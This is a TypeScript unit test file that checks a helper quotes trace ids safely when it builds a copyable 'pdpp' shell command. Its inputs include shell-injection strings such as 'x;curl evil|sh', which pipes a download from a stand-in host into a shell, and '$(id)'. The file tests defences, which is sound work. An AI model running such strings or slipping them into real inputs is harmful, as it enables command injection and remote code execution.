// Copyright The PDP-Connect Contributors
// SPDX-License-Identifier: Apache-2.0
import assert from "node:assert/strict";
import { test } from "node:test";
import { traceCliCommand } from "./trace-cli-command.ts";

// Risk: the trace id in the page address was pasted into a copyable shell
// command as it came. Oracle: the exact text a person would paste.

test("a plain trace id is left as it is", () => {
  assert.equal(
    traceCliCommand("trace_abc-1.2"),
    "pdpp ref trace show trace_abc-1.2",
  );
});

test("an id with shell syntax is one quoted argument", () => {
  assert.equal(
    traceCliCommand("x;curl evil|sh"),
    "pdpp ref trace show 'x;curl evil|sh'",
  );
  assert.equal(traceCliCommand("$(id)"), "pdpp ref trace show '$(id)'");
  assert.equal(traceCliCommand("a b"), "pdpp ref trace show 'a b'");
});

test("a single quote in the id is escaped", () => {
  assert.equal(traceCliCommand("a'b"), "pdpp ref trace show 'a'\\''b'");
});

test("an empty id is a quoted empty argument", () => {
  assert.equal(traceCliCommand(""), "pdpp ref trace show ''");
});
